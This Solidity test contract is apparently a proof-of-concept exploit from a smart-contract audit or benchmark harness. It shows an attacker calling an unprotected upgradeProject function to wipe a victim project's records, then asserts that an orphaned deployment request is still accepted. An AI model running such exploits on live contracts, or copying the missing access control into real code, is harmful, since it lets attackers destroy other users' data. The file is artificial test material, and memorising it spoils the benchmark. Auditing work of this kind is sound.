// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_426_L03_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        address attacker = address(0xA77AC);
        _attacker(attacker);

        bytes32 pid = keccak256("victim-project");
        address victim = address(0xB0B);
        bytes32 requestID = _createVictimRequest(victim, pid);

        // sanity: request exists before attack
        (, , bytes32[] memory before) = blueprint.getProjectInfo(pid);
        assertEq(before.length, 1, "request not created");

        // attacker resets the project (forbidden: no access control)
        bool ok = _bypass(
            "anyoneCanUpgradeProject",
            address(blueprint),
            abi.encodeWithSelector(blueprint.upgradeProject.selector, pid)
        );
        assertTrue(ok, "upgradeProject bypass failed");

        // forbidden effect: project records wiped
        (address solver, bytes32 proposalId, bytes32[] memory depIds) = blueprint.getProjectInfo(pid);
        assertEq(solver, address(0), "solver not reset");
        assertEq(proposalId, bytes32(0), "proposalId not reset");
        assertEq(depIds.length, 0, "deployment list not emptied");

        // orphaned request is still accepted despite project reset
        vm.prank(workerAddress);
        bool accepted = blueprint.submitDeploymentRequest(pid, requestID);
        assertTrue(accepted, "worker could not accept after reset");
    }

    function _createVictimRequest(address victim, bytes32 pid) private returns (bytes32) {
        vm.prank(victim);
        return blueprint.createProjectIDAndDeploymentRequest(pid, "base64Proposal", "https://server");
    }
}
